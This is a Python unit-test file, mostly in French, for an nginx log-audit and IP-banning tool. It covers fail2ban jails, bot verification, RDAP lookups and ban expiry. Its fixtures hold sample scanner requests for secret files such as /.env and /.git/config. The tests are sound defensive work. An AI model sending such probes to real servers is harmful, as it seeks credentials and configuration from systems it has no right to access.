        """2.22 : « Site : aucune requête » alors que fail2ban avait détecté 11 fois l'adresse : ce que fait bannir le jail
        nginx-blocked-probes est dans blocked-probes.log (nos règles de refus y écrivent À LA PLACE du journal du site), qui n'était
        lu nulle part. Les preuves listent maintenant les pages refusées."""
        ip = "11.29.164.196"
        with open(os.path.join(self.logs, "blocked-probes.log"), "w") as f:
            f.write(self.refus(ip, "02/Oct/2026", "/.env", n=3) + self.refus(ip, "02/Oct/2026", "/wp-admin/", n=2))
        with open(os.path.join(self.logs, "blocked-probes.log.1"), "w") as f:
            f.write(self.refus(ip, "30/Sep/2026", "/.git/config?x=1") + self.refus("45.33.32.156", "30/Sep/2026", "/autre", n=4))
        ancien = time.time() - 3 * 86400                                                      # une rotation est plus ancienne que le journal courant
        os.utime(os.path.join(self.logs, "blocked-probes.log.1"), (ancien, ancien))
        _, out, err = self.run_cmd(["bash", self.prog, "prod", "--ban", ip, "--no-prompt"], input_text="n\n")
        self.assertIn("Site : aucune requête (les requêtes REFUSÉES par nginx ne sont pas dans ces journaux : voir ci-dessous)", out)
        self.assertIn("Requêtes REFUSÉES par nginx : 6 requêtes (jours : 30/Sep/2026, 02/Oct/2026)", out)
        self.assertIn("c'est ce que voit le jail nginx-blocked-probes", out)
        self.assertRegex(out, r"\s+3  /\.env \(404\)\n")
        self.assertRegex(out, r"\s+2  /wp-admin/ \(404\)\n")
        self.assertRegex(out, r"\s+1  /\.git/config \(404\)\n")                         # parameters removed
        self.assertNotIn("/autre", out)                                                  # another address is not mixed in
        self.assertIn("+ 6 requêtes refusées par nginx (fichiers sensibles, failles, outils d'attaque), sur 2 jours", out)
        self.assertIn("Preuves : pas de raison contraire trouvée", re.sub(r"\x1b\[[0-9;]*m", "", out))
        # No refused request kept: says it clearly, without inventing evidence
        for nom in ("blocked-probes.log", "blocked-probes.log.1"):
            os.remove(os.path.join(self.logs, nom))
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--ban", ip, "--no-prompt"], input_text="n\n")
        self.assertIn("Requêtes refusées par nginx (blocked-probes.log) : aucune dans les journaux conservés", out)
        self.assertNotIn("Requêtes REFUSÉES par nginx", out)

    def test_lieu_partage_ou_protege_est_un_argument_contre_le_bannissement(self):
        """Une adresse d'un lieu [partagée] (université…) : « la bannir bloquerait toutes les personnes de ce lieu » (argument CONTRE, même
        avec des requêtes refusées) ; un lieu [protégée] : « IP protégée » comme la liste blanche, jamais proposée au bannissement."""
        ip = "11.105.216.7"
        with open(os.path.join(self.logs, "blocked-probes.log"), "w") as f:
            f.write(self.refus(ip, "02/Oct/2026", "/.env", n=3))
        self.lieux("11.105.0.0/16    # ETS - Université   [partagée]\n203.0.113.64/26   # Bureau   [protégée]\n")
        _, out, err = self.run_cmd(["bash", self.prog, "prod", "--ban", ip, "--no-prompt"], input_text="n\n")
        propre = re.sub(r"\x1b\[[0-9;]*m", "", out)
        self.assertIn("Lieu (/etc/default/nginx-tools-ip-location.conf)", propre)
        self.assertIn("ETS - Université (plage 11.105.0.0/16) — options : partagee", propre)
        self.assertIn("adresse PARTAGÉE (ETS - Université) : la bannir bloquerait toutes les personnes de ce lieu", propre)
        self.assertIn("Requêtes REFUSÉES par nginx : 3 requêtes", propre)                               # both arguments are presented
        self.assertIn("Listes : liste blanche : aucun fichier ; lieux ", err)                            # fichiers lus, sur la sortie d'erreur
        # Protected place: treated like the white list (warning, investigation: protected IP)
        with open(os.path.join(self.logs, "rencontres_linux_quebec_prod-access.log"), "w") as f:
            f.writelines(f'203.0.113.70 - - [02/Oct/2026:10:00:{i:02d} -0400] "GET /.env HTTP/1.1" 404 300 "-" "python-requests/2"\n' for i in range(12))
        _, out, _ = self.run_cmd(["bash", self.prog, "--investigate", "203.0.113.70"])
        self.assertIn("IP protégée (lieu protégé : Bureau (plage 203.0.113.64/26))", out)
        # A place only [shared] is NOT "protected": the investigation continues
        with open(os.path.join(self.logs, "rencontres_linux_quebec_prod-access.log"), "w") as f:
            f.writelines(f'11.105.216.7 - - [02/Oct/2026:10:00:{i:02d} -0400] "GET /.env HTTP/1.1" 404 300 "-" "python-requests/2"\n' for i in range(12))
        _, out, _ = self.run_cmd(["bash", self.prog, "--investigate", "11.105.216.7"])
        self.assertNotIn("IP protégée", out)

    def test_recidiviste_indique_ce_que_l_adresse_a_demande(self):
        """2.22 : « récidiviste : 2 jours (…), jail nginx-blocked-probes — bannissements temporaires répétés » sans dire pourquoi : la
        raison cite maintenant les pages refusées par nginx (« a demandé : /.env (404) ×3, … »)."""
        ip = "11.89.160.73"
        with open(os.path.join(self.logs, "blocked-probes.log"), "w") as f:
            f.write(self.refus(ip, "25/Sep/2026", "/.env", n=3) + self.refus(ip, "25/Sep/2026", "/wp-admin/", n=2))
        with open(os.path.join(self.logs, "blocked-probes.log.1"), "w") as f:
            f.write(self.refus(ip, "18/Sep/2026", "/.env", n=2))
        with open(os.path.join(self.logs, "blocked-probes.log.2"), "w") as f:
            f.write(self.refus(ip, "15/Sep/2026", "/.git/config"))
        fichier = f"{self.logs}/blocked-probes.log"
        self.mock("fail2ban-client", f'case "$2" in "") echo \'`- Jail list:\tnginx-blocked-probes\';; '
                                     f'*) echo "|- Banned IP list:\t{ip}"; echo \'`- File list:\t{fichier}\';; esac')
        rc, out, err = self.report("--fail2ban")
        self.assertEqual(rc, 0, err)
        propre = re.sub(r"\x1b\[[0-9;]*m", "", out)
        self.assertRegex(propre, rf"▶ {re.escape(ip)} — 3 jours \(.*\), jail nginx-blocked-probes, a demandé : /\.env \(404\) ×5, /wp-admin/ \(404\) ×2, /\.git/config \(404\) ×1")

    def test_lecture_de_chaque_fichier_seulement_avec_details(self):
        """2.21 : les lignes « [ 5 s]   lecture de odoo-catchall-444.log.14.gz (30 Ko) » (une par fichier de rotation) ne s'affichent
        qu'avec --details ; les autres étapes (« Preuves pour… », « Section… ») restent visibles avec --verbose."""
        for nom, contenu in (("odoo-catchall-444.log", catchall("11.89.160.73", "25/Sep/2026")), ("odoo-catchall-444.log.1", catchall("11.89.160.73", "18/Sep/2026"))):
            with open(os.path.join(self.logs, nom), "w") as f:
                f.write(contenu)
        with gzip.open(os.path.join(self.logs, "odoo-catchall-444.log.2.gz"), "wt") as f:
            f.write(catchall("11.89.160.73", "15/Sep/2026"))
        self.add(acc("11.89.160.73", "25/Sep/2026", "10:00:00", "/event", 200, "Mozilla/5.0 (X11; Linux x86_64) Firefox/130.0"))
        ban = ["bash", self.prog, "prod", "--ban", "11.89.160.73", "--no-prompt", "--verbose"]       # the "evidence" precedes the confirmation
        _, out, err = self.run_cmd(ban, input_text="n\n")
        self.assertIn("Preuves pour 11.89.160.73 : journaux du capteur catch-all", err)
        self.assertNotIn("lecture de odoo-catchall-444.log", err, "« lecture de… » sans --details")
        _, out, err = self.run_cmd(ban + ["--details"], input_text="n\n")
        self.assertIn("Preuves pour 11.89.160.73 : journaux du capteur catch-all", err)
        for fichier in ("odoo-catchall-444.log ", "odoo-catchall-444.log.1 ", "odoo-catchall-444.log.2.gz "):
            self.assertRegex(err, r"\[\s*\d+ s\]   lecture de " + re.escape(fichier) + r"\(\d+ Ko\)")

    def test_enquete_affiche_le_fournisseur_d_acces(self):
        """2.19 : --investigate affiche le propriétaire du bloc d'adresses (RDAP via rdap.org, sinon whois) ; réseau, pays, adresse
        de signalement d'abus. Rapport ordinaire : aucune interrogation réseau."""
        rdap = {"name": "VL-Q-RES", "country": "CA", "port43": "whois.arin.net",
                "cidr0_cidrs": [{"v4prefix": "11.40.0.0", "length": 14}],
                "entities": [{"roles": ["registrant"], "vcardArray": ["vcard", [["version", {}, "text", "4.0"],
                                                                               ["fn", {}, "text", "Videotron Ltee"]]],
                              "entities": [{"roles": ["abuse"], "vcardArray": ["vcard", [["email", {}, "text", "abuse@videotron.ca"]]]}]}]}
        import json
        self.write("rdap.json", json.dumps(rdap))
        self.mock("curl", f'echo "$@" >> {self.d}/curl.log; [[ "$*" == *rdap.org/ip/11.42.88.181* ]] && cat {self.d}/rdap.json || exit 22')
        self.add(acc("11.42.88.181", "01/Oct/2026", "23:02:14", "/event", 200, "Mozilla/5.0 (X11; Linux x86_64) Firefox/130.0"))
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "11.42.88.181", "--no-prompt"])
        self.assertIn("Propriétaire du bloc d'adresses : Videotron Ltee (organisation ; pas forcément un fournisseur d'accès) — pays CA (Canada)", out)
        self.assertIn("réseau VL-Q-RES (11.40.0.0/14) — source RDAP (whois.arin.net)", out)
        # 2.209: name of the country in the language of the program; request without HTTP/1.1 (414): its real status, not the size
        self.write("rdap.json", json.dumps({**rdap, "country": "RU"}))
        with_414 = '11.42.88.181 - - [01/Oct/2026:23:02:15 -0400] "HEAD /en_ca/en_ca" 414 0 "-" "-"'
        self.add(with_414)
        cache = {"NGINX_TOOLS_IP_CACHE": "off"}
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "11.42.88.181", "--no-prompt"], cache)
        self.assertIn("— pays RU (Russie)", out)
        self.assertIn("(200 = 1, 414 = 1)", out)
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "11.42.88.181", "--no-prompt", "--lang", "en"], cache)
        self.assertIn("country RU (Russia)", out)
        self.write("rdap.json", json.dumps({**rdap, "country": "ZZ"}))                      # unknown code: the code alone
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "11.42.88.181", "--no-prompt"], cache)
        self.assertRegex(out, r"— pays ZZ\s")
        self.write("rdap.json", json.dumps(rdap))
        self.assertIn("signalement d'abus : abuse@videotron.ca", out)
        # --verbose est transmis au composant : ses commandes (curl) s'affichent
        _, out, err = self.run_cmd(["bash", self.prog, "prod", "--investigate", "11.42.88.181", "--no-prompt", "--verbose"])
        self.assertIn("+ curl -fsSL --max-time 10 -H Accept: application/rdap+json https://rdap.org/ip/11.42.88.181", out + err)
        self.assertIn("Propriétaire du bloc d'adresses : Videotron Ltee (organisation", out)
        # rdap.org injoignable, whois disponible
        self.mock_exit("curl", 22)
        self.mock("whois", 'printf "NetRange: 11.40.0.0 - 11.43.255.255\nNetName: VL-Q-RES\nOrgName: Videotron Ltee\nCountry: CA\nOrgAbuseEmail: abuse@videotron.ca\n"')
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "11.42.88.181", "--no-prompt"])
        self.assertIn("Propriétaire du bloc d'adresses : Videotron Ltee (organisation ; pas forcément un fournisseur d'accès) — pays CA (Canada)", out)
        self.assertIn("source whois", out)
        # Ni l'un ni l'autre
        self.mock_exit("whois", 1)
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "11.42.88.181", "--no-prompt"])
        self.assertIn("Propriétaire du bloc d'adresses : inconnu", out)
        # Ordinary report: nothing sent to rdap.org
        open(os.path.join(self.d, "curl.log"), "w").close()
        self.mock("curl", f'echo "$@" >> {self.d}/curl.log; exit 1')
        self.report()
        with open(os.path.join(self.d, "curl.log")) as f:
            self.assertNotIn("rdap.org", f.read())


if __name__ == "__main__":
    unittest.main()


VULTR_RDAP = ('{"name": "NET-140-82-6-0-23", "country": "US", "port43": "whois.arin.net",'
              ' "cidr0_cidrs": [{"v4prefix": "11.82.6.0", "length": 23}],'
              ' "entities": [{"roles": ["registrant"], "vcardArray": ["vcard", [["fn", {}, "text", "Vultr Holdings, LLC"]]]},'
              ' {"roles": ["abuse"], "vcardArray": ["vcard", [["email", {}, "text", "abuse@vultr.com"]]]}]}')


class ChkNginxLogs297(ChkNginxLogs):
    """2.97 --verify-bots : les adresses refusées en 403 par bot_blocker.conf sont-elles vraiment des robots ? Personne (équipe, compte Odoo,
    navigation normale) : exemption proposée ; moteur au nom DNS vérifié : robot confirmé ; nom faux : imposteur ; CDN : jamais exempté."""

    def setUp(self):
        super().setUp()
        import datetime
        self.d0 = datetime.date.today().strftime("%d/%b/%Y")
        import shutil
        from helpers import SCRIPTS_DIR
        shutil.copytree(os.path.join(SCRIPTS_DIR, "nginx"), os.path.join(os.path.dirname(self.prog), "nginx"), dirs_exist_ok=True)     # bot_blocker.conf, Cloudflare ranges
        self.exempt = self.path("etc-default", "nginx-tools-bot-exempt.conf")
        self.env["NGINX_TOOLS_BOT_EXEMPT"] = self.exempt
        self.mock("journalctl", 'echo "2026-11-01T09:00:00-0400 odoo18 odoo[1]: 2026-11-01 13:00:00,1 1 INFO base odoo.addons.base.models.res_users: '
                                'Login successful for db:base login:benevole@exemple.org from 203.0.113.9"')

    def ligne(self, ip, s, url, code, ua):
        return f'{ip} - - [{self.d0}:10:00:{s:02d} -0400] "GET {url} HTTP/1.1" {code} 300 "-" "{ua}"\n'

    def journal_type(self):
        navigateur = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36"
        lignes = [self.ligne("203.0.113.9", i, f"/s{i}", 403, "python-requests/2.32") for i in range(4)]          # compte Odoo
        lignes += [self.ligne("198.51.100.20", i, f"/p{i}", 200, navigateur) for i in range(5)]                     # navigation normale...
        lignes += [self.ligne("198.51.100.20", 10 + i, "/api", 403, "Wget/1.21") for i in range(2)]                # ...et un script
        lignes += [self.ligne("11.200.0.5", i, f"/x{i}", 403, "Mozilla/5.0 (compatible; SemrushBot/7)") for i in range(6)]   # robot
        lignes += [self.ligne("11.83.10.20", i, "/a", 403, "Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)") for i in range(3)]  # faux Ahrefs
        lignes += [self.ligne("11.150.0.9", i, "/b", 200, "Mozilla/5.0 Chrome/130") for i in range(3)]             # jamais refusée
        with open(self.access, "w") as f:
            f.writelines(lignes)

    def test_297_verdicts(self):
        self.journal_type()
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--verify-bots", "--no-prompt"])
        self.assertEqual(rc, 0, err)
        t = " ".join(out.split())
        self.assertRegex(t, r"203\.0\.113\.9 403 ×4 python-requests/2\.32 Verdict : probablement une PERSONNE")
        self.assertIn("compte Odoo connecté depuis cette adresse : benevole@exemple.org", t)
        self.assertRegex(t, r"198\.51\.100\.20 403 ×2 Wget/1\.21 Verdict : probablement une PERSONNE")
        self.assertIn("5 pages vues normalement avec un navigateur depuis cette adresse", t)
        self.assertRegex(t, r"11\.200\.0\.5 403 ×6 .*SemrushBot.* Verdict : robot \(aucun signe d'une personne\)")
        self.assertRegex(t, r"11\.83\.10\.20 .* Verdict : imposteur \(se dit AhrefsBot, mais nom DNS : ip20\.ip-51-75-10\.eu")
        self.assertNotIn("11.150.0.9", t)
        self.assertIn("sudo nginx-log-audit.sh --bot-exempt IP", t)
        self.assertIn("203.0.113.9 198.51.100.20", t)
        self.assertFalse(os.path.exists(self.exempt), "--verify-bots n'écrit rien sans confirmation")

    def test_297_moteur_au_nom_verifie_et_equipe(self):
        self.liste_blanche("11.148.77.5   # Étienne (cellulaire)\n")
        self.mock("host", 'case "$1" in 11.60.0.7) echo "x pointer crawl-11-60-0-7.ahrefs.com.";; 11.83.10.20) echo "x pointer ip20.ip-51-75-10.eu.";; *) exit 1;; esac')
        self.mock("getent", '[[ "$1" == ahosts && "$2" == crawl-11-60-0-7.ahrefs.com ]] && echo "11.60.0.7 STREAM x"; exit 0')
        with open(self.access, "w") as f:
            f.writelines([self.ligne("11.60.0.7", 1, "/c", 403, "Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)"),
                          self.ligne("11.148.77.5", 2, "/d", 403, "python-requests/2.31")])
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--verify-bots", "--no-prompt"])
        t = " ".join(out.split())
        self.assertIn("robot confirmé (AhrefsBot : nom DNS vérifié crawl-11-60-0-7.ahrefs.com)", t)
        self.assertRegex(t, r"11\.148\.77\.5 .* probablement une PERSONNE .* adresse de l'équipe \(liste blanche\)")

    def test_297_rapport_section_1_bis_et_desactivation(self):
        self.journal_type()
        rc, out, err = self.report()
        self.assertIn("--- [1 bis] Robots refusés (403) : sont-ils vraiment des robots ? ---", out)
        open(self.access, "w").close()
        self.journal_type()
        rc, out, err = self.report("--no-verify-bots")
        self.assertNotIn("[1 bis]", out)

    def test_297_bot_exempt_ecrit_la_liste_et_refuse_un_cdn(self):
        faux = os.path.join(os.path.dirname(self.prog), "nginx-hardening.sh")
        with open(faux, "w") as f:
            f.write(f'#!/bin/sh\necho "$@" >> {self.d}/hardening.log\n')
        os.chmod(faux, 0o755)
        cdn = "173.245.48.10"                                   # plage Cloudflare (nginx/cdn/cloudflare-ips.txt)
        rc, out, err = self.run_cmd(["bash", self.prog, "--bot-exempt", cdn, "--yes"])
        self.assertNotEqual(rc, 0)
        self.assertIn("adresse de CDN", err)
        rc, out, err = self.run_cmd(["bash", self.prog, "--bot-exempt", "203.0.113.9", "--yes", "--reason", "script de Jean"],
                                    env_extra={"NGINX_TOOLS_BOT_EXEMPT": self.exempt})
        self.assertEqual(rc, 0, out + err)
        texte = open(self.exempt, encoding="utf-8").read()
        self.assertRegex(texte, r"(?m)^203\.0\.113\.9 +# script de Jean  \[temporaire \d{4}-\d{2}-\d{2} \d{2}:\d{2}:\d{2}\]$")
        self.assertIn("--dns-refresh", open(f"{self.d}/hardening.log").read().split())          # nginx updated at once
        self.assertNotIn("--check", open(f"{self.d}/hardening.log").read())                 # no setup check for this action
        rc, out, err = self.run_cmd(["bash", self.prog, "--bot-exempt", "203.0.113.9", "--yes"])
        self.assertIn("déjà exemptée", out)
        self.journal_type()
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--verify-bots", "--no-prompt"])
        self.assertIn("déjà exemptée (script de Jean jusqu'au", " ".join(out.split()))
        rc, out, err = self.run_cmd(["bash", self.prog, "--bot-exempt", "pas-une-ip", "--yes"])
        self.assertEqual(rc, 2)


class ChkNginxLogs272(ChkNginxLogs):
    """2.72 : serveur loué reconnu par le propriétaire du bloc (RDAP) quand le DNS inverse ne le montre pas ; comptes Odoo cherchés seulement si
    l'adresse a demandé une page de session (connexion, back-office, compte client)."""

    def setUp(self):
        super().setUp()
        self.env["NGINX_TOOLS_IP_CACHE"] = self.path("cache-ip", "x")[:-2]
        self.mock("curl", 'for a in "$@"; do case "$a" in *rdap.org/ip/11.82.7.85) echo \'' + VULTR_RDAP + '\'; exit 0;; esac; done; exit 1')

    def pages_emploi(self, ip, extra=()):
        pages = ["/careers", "/jobs", "/join-us", "/about/careers", "/company/careers", "/en_CA/careers", "/en_CA/jobs", "/work-with-us",
                 "/careers/openings", "/en/careers"]
        self.add(*(acc(ip, "15/Oct/2026", f"00:14:0{k % 10}", p, 404) for k, p in enumerate(pages)), *extra)

    def test_272_hebergeur_reconnu_par_rdap(self):
        self.pages_emploi("11.82.7.85")
        rc, out, err = self.run_cmd(["bash", self.prog, "prod", "--investigate", "11.82.7.85", "--no-prompt"])
        self.assertEqual(rc, 0, err)
        self.assertIn("Serveur loué chez un hébergeur : Vultr Holdings, LLC (propriétaire du bloc, RDAP ; DNS inverse : aucun)", out)
        self.assertIn("Score 2/7", out)                                   # burst + rented server

    def test_272_sans_proprietaire_hebergeur_indice_non_coche(self):
        self.pages_emploi("11.82.7.86")                                   # curl fails for this address: owner unknown
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "11.82.7.86", "--no-prompt"])
        self.assertIn("[ ] Serveur loué : aucun DNS inverse", out)

    def test_272_comptes_odoo_seulement_avec_une_page_de_session(self):
        self.pages_emploi("11.82.7.85")
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "11.82.7.85", "--no-prompt"])
        self.assertIn("Comptes Odoo actifs pendant ces requêtes : non recherchés", out)
        self.pages_emploi("11.82.7.87", extra=[acc("11.82.7.87", "15/Oct/2026", "00:15:00", "/en_CA/web/login", 200)])
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "11.82.7.87", "--no-prompt"])
        self.assertNotIn("non recherchés", out)
        self.assertRegex(out, r"Comptes Odoo (actifs pendant ces requêtes : aucun trouvé|\(base\))")



class ChkNginxLogs273(ChkNginxLogs):
    """2.73 : un bannissement au pare-feu expire ; durée selon la provenance de l'adresse (hébergeur, fournisseur d'accès, inconnue), échéance écrite
    dans bans.tsv, levée par --unban-expired (cron quotidien)."""

    def setUp(self):
        super().setUp()
        self.mock("iptables", f'F={self.d}/rules; touch $F; o=$1; shift; case $o in -C) grep -qxF "$*" $F;; '
                              f'-I) echo "$*" >> $F;; -D) grep -vxF "$*" $F > $F.t; mv $F.t $F;; -S) sed "s/^/-A /" $F;; esac')
        self.cron = self.path("cron.d", "x")[:-2]
        os.makedirs(self.cron, exist_ok=True)
        self.env["NGINX_LOG_AUDIT_CRON_DIR"] = self.cron
        self.journal = os.path.join(self.env["NGINX_LOG_AUDIT_STATE_DIR"], "bans.tsv")

    def lignes_journal(self, ip):
        return [l.rstrip("\n").split("\t") for l in open(self.journal, encoding="utf-8") if l.split("\t")[2] == ip]

    def regles(self):
        return open(os.path.join(self.d, "rules"), encoding="utf-8").read()

    @unittest.skipUnless(os.geteuid() == 0, "--ban exige root")
    def test_273_ban_hebergeur_echeance_selon_la_provenance(self):
        import datetime
        self._preuves_sqli("11.22.62.38")                                  # reverse DNS: ec2-...amazonaws.com
        rc, out, err = self.run_cmd(["bash", self.prog, "--ban", "11.22.62.38", "--yes"])
        self.assertEqual(rc, 0, out + err)
        jour = (datetime.datetime.now() + datetime.timedelta(days=30)).strftime("%Y-%m-%d")
        self.assertIn(f"jusqu'au {jour}", out)
        self.assertIn("(30 jours, BAN_DAYS_HOSTING)", out)
        self.assertIn("Provenance : hébergeur : ec2-11-22-62-38.us-east-2.compute.amazonaws.com.", out)
        banni = [c for c in self.lignes_journal("11.22.62.38") if c[1] == "banni"][-1]
        self.assertTrue(banni[5].startswith(jour), banni)
        self.assertEqual(banni[6], "hébergeur : ec2-11-22-62-38.us-east-2.compute.amazonaws.com")
        cron = open(os.path.join(self.cron, "nginx-log-audit-expiry"), encoding="utf-8").read()
        self.assertRegex(cron, r"23 4 \* \* \* root bash \S+nginx-log-audit\.sh --unban-expired --yes --no-prompt")

    @unittest.skipUnless(os.geteuid() == 0, "--ban exige root")
    def test_273_ban_days_par_bannissement_et_par_cle(self):
        self._preuves_sqli("11.22.62.38")
        rc, out, _ = self.run_cmd(["bash", self.prog, "--ban", "11.22.62.38", "--yes", "--ban-days", "0"])
        self.assertEqual(rc, 0, out)
        self.assertIn("sans expiration (--ban-days=0)", out)
        self.assertEqual([c for c in self.lignes_journal("11.22.62.38") if c[1] == "banni"][-1][5], "jamais")
        rc, _, err = self.run_cmd(["bash", self.prog, "--ban-days", "-3", "--ban", "11.22.62.38", "--yes"])
        self.assertNotEqual(rc, 0)
        self.assertIn("entre 0 et 36500", err)
        rc, _, err = self.run_cmd(["bash", self.prog, "--ban-days", "30", "--unban-expired"])
        self.assertNotEqual(rc, 0)
        self.assertIn("--ban-days s'utilise avec --ban", err)

    def _trois_bannissements(self):
        with open(os.path.join(self.d, "rules"), "w") as f:
            f.write("INPUT -s 11.9.9.1 -j DROP\nINPUT -s 11.9.9.2 -j DROP\nINPUT -s 11.9.9.3 -j DROP\n")
        os.makedirs(os.path.dirname(self.journal), exist_ok=True)
        with open(self.journal, "w", encoding="utf-8") as f:
            f.write("2025-01-01 10:00\tbanni\t11.9.9.1\t-\troot via ligne de commande\n")               # before 2.73: no expiry
            f.write("2026-10-01 10:00\tbanni\t11.9.9.2\tsondes\troot via ligne de commande\t2099-01-01 00:00\tinconnue\n")

    @unittest.skipUnless(os.geteuid() == 0, "--unban-expired exige root")
    def test_273_unban_expired_leve_seulement_les_echus(self):
        self._trois_bannissements()
        rc, out, err = self.run_cmd(["bash", self.prog, "--unban-expired", "--yes", "--no-prompt"])
        self.assertEqual(rc, 0, out + err)
        self.assertNotIn("11.9.9.1", self.regles())                       # 2025-01-01 + 365 days (origin unknown): expired, lifted
        self.assertIn("11.9.9.2", self.regles())                          # expiry 2099: kept
        self.assertIn("11.9.9.3", self.regles())                          # absent from the journal: date unknown, kept
        self.assertIn("1 levée(s), 0 échec(s).", out)
        self.assertIn("date inconnue (absente du journal) : inchangé", out)
        evenements = [c[1] for c in self.lignes_journal("11.9.9.1")]
        self.assertEqual(evenements, ["banni", "echeance", "leve"])
        echeance = [c for c in self.lignes_journal("11.9.9.1") if c[1] == "echeance"][0]
        self.assertEqual(echeance[5], "2026-01-01 10:00")
        self.assertIn("BAN_DAYS_OTHER", echeance[3])

    @unittest.skipUnless(os.geteuid() == 0, "--unban-expired exige root")
    def test_273_unban_expired_sans_terminal_ni_yes_apercu_seulement(self):
        self._trois_bannissements()
        rc, out, _ = self.run_cmd(["bash", self.prog, "--unban-expired", "--no-prompt"], input_text="")
        self.assertEqual(rc, 0, out)
        self.assertIn("Aperçu seulement", out)
        self.assertIn("11.9.9.1", self.regles())

    @unittest.skipUnless(os.geteuid() == 0, "--investigate lit le pare-feu en root")
    def test_273_investigate_affiche_l_echeance(self):
        self._trois_bannissements()
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "11.9.9.2", "--no-prompt"])
        self.assertIn("(bannissement manuel, échéance 2099-01-01 00:00 ; levée : nginx-log-audit.sh --unban 11.9.9.2)", out)
        _, out, _ = self.run_cmd(["bash", self.prog, "prod", "--investigate", "11.9.9.1", "--no-prompt"])
        self.assertIn("échéance non fixée (--unban-expired la calcule)", out)



class ChkNginxLogs274(ChkNginxLogs):
    """2.74 : --unban lève TOUS les bannissements de l'adresse (règle manuelle, jails fail2ban trouvés par le programme, liste CrowdSec avec une exception
    pour la synchronisation), sauf pour --unban-check et --unban-expired (bannissement manuel seulement)."""
    IP = "11.231.237.214"

    def setUp(self):
        super().setUp()
        d = self.d
        self.mock("iptables", f'F={d}/rules; touch $F; o=$1; shift; case $o in -C) grep -qxF "$*" $F;; '
                              f'-I) echo "$*" >> $F;; -D) grep -vxF "$*" $F > $F.t; mv $F.t $F;; -S) sed "s/^/-A /" $F;; esac')
        self.mock("fail2ban-client", f"""L={d}/f2b.log; touch $L
case "$1" in
  ping) exit 0;;
  status) if [ -z "$2" ]; then printf '%s\\n' '|- Number of jail:	2' '`- Jail list:	nginx-badrequests, sshd'
          elif [ "$2" = nginx-badrequests ] && [ -f {d}/f2b-banni ] && ! grep -q unbanip $L; then printf '%s\\n' '   `- Banned IP list:	{self.IP}'
          else printf '%s\\n' '   `- Banned IP list:	'; fi;;
  set) echo "$*" >> $L;;
esac""")
        self.mock("ipset", f'F={d}/ipset; touch $F; case "$1" in test) grep -qxF "$2 $3" $F;; del) grep -vxF "$2 $3" $F > $F.t; mv $F.t $F;; *) exit 0;; esac')
        self.allow = os.path.join(d, "sync-crowdsec-blocklist.allow")
        self.env["SYNC_CROWDSEC_ALLOW_FILE"] = self.allow
        self.journal = os.path.join(self.env["NGINX_LOG_AUDIT_STATE_DIR"], "bans.tsv")

    def lire(self, nom):
        chemin = os.path.join(self.d, nom)
        return open(chemin, encoding="utf-8").read() if os.path.exists(chemin) else ""

    @unittest.skipUnless(os.geteuid() == 0, "--unban exige root")
    def test_274_unban_leve_le_jail_fail2ban_lui_meme(self):
        open(os.path.join(self.d, "f2b-banni"), "w").close()
        rc, out, err = self.run_cmd(["bash", self.prog, "--unban", self.IP, "--yes", "--reason", "visiteur légitime"])
        self.assertEqual(rc, 0, out + err)
        self.assertIn("fail2ban : jail nginx-badrequests", out)
        self.assertIn(f"set nginx-badrequests unbanip {self.IP}", self.lire("f2b.log"))
        self.assertNotIn("set sshd", self.lire("f2b.log"))
        self.assertNotIn("fail2ban-client set <jail>", out)               # no command left to the administrator
        self.assertIn(f"{self.IP} n'est plus bannie : fail2ban nginx-badrequests.", out)
        leve = [l.split("\t") for l in open(self.journal, encoding="utf-8") if l.split("\t")[1] == "leve"][-1]
        self.assertEqual(leve[2], self.IP)
        self.assertIn("levé : fail2ban nginx-badrequests — visiteur légitime", leve[3])

    @unittest.skipUnless(os.geteuid() == 0, "--unban exige root")
    def test_274_unban_pare_feu_et_crowdsec_avec_exception(self):
        with open(os.path.join(self.d, "rules"), "w") as f:
            f.write(f"INPUT -s {self.IP} -j DROP\n")
        with open(os.path.join(self.d, "ipset"), "w") as f:
            f.write(f"crowdsec-blocklist-v4 {self.IP}\n")
        rc, out, err = self.run_cmd(["bash", self.prog, "--unban", self.IP, "--yes"])
        self.assertEqual(rc, 0, out + err)
        self.assertNotIn(self.IP, self.lire("rules"))
        self.assertNotIn(self.IP, self.lire("ipset"))
        self.assertRegex(open(self.allow, encoding="utf-8").read(), rf"^{re.escape(self.IP)}  # \d{{4}}-\d\d-\d\d \d\d:\d\d nginx-log-audit\.sh --unban")
        self.assertIn("pare-feu, CrowdSec crowdsec-blocklist-v4", out)
        rc, out, _ = self.run_cmd(["bash", self.prog, "--unban", self.IP, "--yes"])           # nothing left: no second exception line
        self.assertIn("rien à lever", out)
        self.assertEqual(open(self.allow, encoding="utf-8").read().count(self.IP), 1)

    @unittest.skipUnless(os.geteuid() == 0, "--unban exige root")
    def test_274_portee_manuelle_pour_unban_check_et_unban_expired(self):
        open(os.path.join(self.d, "f2b-banni"), "w").close()
        rc, out, _ = self.run_cmd(["bash", self.prog, "--unban", self.IP, "--yes"], env_extra={"NGINX_LOG_AUDIT_UNBAN_SCOPE": "manual"})
        self.assertEqual(rc, 0, out)
        self.assertIn("Aucune règle de bannissement manuel", out)
        self.assertNotIn("unbanip", self.lire("f2b.log"))
        s = open(self.prog, encoding="utf-8").read()
        self.assertIn('NGINX_LOG_AUDIT_UNBAN_SCOPE=manual relancer_action --unban "$ip" --yes --reason "réévaluation (--unban-check)', s)
